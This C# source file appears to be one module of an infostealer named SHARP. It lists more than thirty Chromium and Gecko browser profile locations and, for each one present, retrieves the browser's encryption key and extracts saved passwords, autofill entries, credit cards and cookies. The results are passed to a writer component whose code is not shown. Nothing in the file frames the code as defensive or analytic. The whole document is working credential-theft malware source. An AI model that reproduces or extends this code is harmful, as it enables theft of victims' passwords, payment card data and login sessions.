using System;
using System.Collections.Generic;
using System.IO;
using System.Threading.Tasks;

namespace SHARP
{
    class Browsers
    {
        static string LocalApplicationData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        static string ApplicationData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        public static async Task ChromiumBrowsers()
        {
            var paths = new Dictionary<string, string>
            {
                { "Google", Path.Combine(LocalApplicationData, "Google", "Chrome", "User Data") },
                { "Yandex", Path.Combine(LocalApplicationData, "Yandex", "YandexBrowser", "User Data") },
                { "Edge", Path.Combine(LocalApplicationData, "Microsoft", "Edge", "User Data") },
                { "Opera", Path.Combine(ApplicationData, "Opera Software", "Opera Stable") },
                { "Opera GX", Path.Combine(ApplicationData, "Opera Software", "Opera GX Stable") },
                { "Brave", Path.Combine(LocalApplicationData, "BraveSoftware", "Brave-Browser", "User Data") },
                { "Chromium", Path.Combine(LocalApplicationData, "Chromium", "User Data") },
                { "Dragon", Path.Combine(LocalApplicationData, "Comodo", "Dragon", "User Data") },
                { "EpicPrivacy", Path.Combine(LocalApplicationData, "Epic Privacy Browser", "User Data") },
                { "Iridium", Path.Combine(LocalApplicationData, "Iridium", "User Data") },
                { "Slimjet", Path.Combine(LocalApplicationData, "Slimjet", "User Data") },
                { "UR-Browser", Path.Combine(LocalApplicationData, "UR Browser", "User Data") },
                { "Vivaldi", Path.Combine(LocalApplicationData, "Vivaldi", "User Data") },
                { "Google(x86)", Path.Combine(LocalApplicationData, "Google(x86)", "Chrome", "User Data") },
                { "MapleStudio", Path.Combine(LocalApplicationData, "MapleStudio", "ChromePlus", "User Data") },
                { "7Star", Path.Combine(LocalApplicationData, "7Star", "7Star", "User Data") },
                { "CentBrowser", Path.Combine(LocalApplicationData, "CentBrowser", "User Data") },
                { "Chedot", Path.Combine(LocalApplicationData, "Chedot", "User Data") },
                { "Kometa", Path.Combine(LocalApplicationData, "Kometa", "User Data") },
                { "Elements Browser", Path.Combine(LocalApplicationData, "Elements Browser", "User Data") },
                { "Uran", Path.Combine(LocalApplicationData, "uCozMedia", "Uran", "User Data") },
                { "Amigo", Path.Combine(LocalApplicationData, "Amigo", "User", "User Data") },
                { "Atom", Path.Combine(LocalApplicationData, "Mail.Ru", "Atom", "User Data") },
                { "Torch", Path.Combine(LocalApplicationData, "Torch", "User Data") },
                { "360Browser", Path.Combine(LocalApplicationData, "360Browser", "Browser", "User Data")}
            };

            List<Task> tasks = new List<Task>();

            foreach (var path in paths)
            {
                if (Directory.Exists(path.Value))
                {
                    tasks.Add(RunChromiumBrowser(path));
                }
            }

            await Task.WhenAll(tasks);


       //     foreach (var path in paths) await RunBrowserv20(path);
        }

        public static async Task GeckoBrowsers()
        {
            var paths = new Dictionary<string, string>
            {
                { "Firefox", Path.Combine(ApplicationData, "Mozilla", "Firefox", "Profiles") },
                { "Thunderbird", Path.Combine(ApplicationData, "Thunderbird", "Profiles") },
                { "SeaMonkey", Path.Combine(ApplicationData, "Mozilla", "SeaMonkey", "Profiles") },
                { "BlackHawk", Path.Combine(ApplicationData, "NETGATE Technologies", "BlackHawk", "Profiles") },
                { "Cyberfox", Path.Combine(ApplicationData, "8pecxstudios", "Cyberfox", "Profiles") },
                { "K-Meleon", Path.Combine(ApplicationData, "K-Meleon", "Profiles") },
                { "icecat", Path.Combine(ApplicationData, "Mozilla", "icecat", "Profiles") },
                { "Pale Moon", Path.Combine(ApplicationData, "Moonchild Productions", "Pale Moon", "Profiles") },
                { "IceDragon", Path.Combine(ApplicationData, "Comodo", "IceDragon", "Profiles") },
                { "Waterfox", Path.Combine(ApplicationData, "Waterfox", "Profiles") },
                { "Postbox", Path.Combine(ApplicationData, "Postbox", "Profiles") },
                { "Flock", Path.Combine(ApplicationData, "Flock", "Browser") }
            };



            List<Task> tasks = new List<Task>();

            foreach (var path in paths)
            {
                if (Directory.Exists(path.Value))
                {
                    tasks.Add(RunGeckoBrowser(path));
                }
            }

            await Task.WhenAll(tasks);
        }



        private static async Task RunGeckoBrowser(KeyValuePair<string, string> path)
        {
            await Task.Run(async () =>
            {
                var cookies = await GBRWSR.GetCookies(path.Value);
                if (cookies.Length > 0) 
                { 
                    await Writer.WriteCookies(cookies, path.Key);
                }
            });
        }




        private static async Task RunBrowserv20(KeyValuePair<string, string> path)
        {
            if (Directory.Exists(path.Value))
            {
                await Task.Run(async () =>
                {
                    var cookies = await V20Collect.GetCookiesFromBrowser(path);
                    if (cookies.Length > 0)
                    {
                        await Writer.WriteCookies(cookies, path.Key);
                    }
                });
            }
        }

        private static async Task RunChromiumBrowser(KeyValuePair<string, string> path)
        {
            byte[] _encrKey = await BRWSR.GetEncryptionKey(path.Value);
            await Task.Run(async () =>
            {
                var passwords = await BRWSR.GetPasswords(path.Value, _encrKey);
                if (passwords.Length > 0)
                {
                await Writer.WritePasswords(passwords);
                }
            });

            await Task.Run(async () =>
            {
             var autofiles = await BRWSR.GetAutoFiles(path.Value);
             if (autofiles.Length > 0)
             {
                 await Writer.WriteAutoFill(autofiles, path.Key);
             }
            });
            
            await Task.Run(async () =>
            {
            var creditcards = await BRWSR.GetCreditCards(path.Value, _encrKey);
            if (creditcards.Length > 0)
            {
                await Writer.WriteCreditCards(creditcards, path.Key);
            }
            });
        }
    }
}
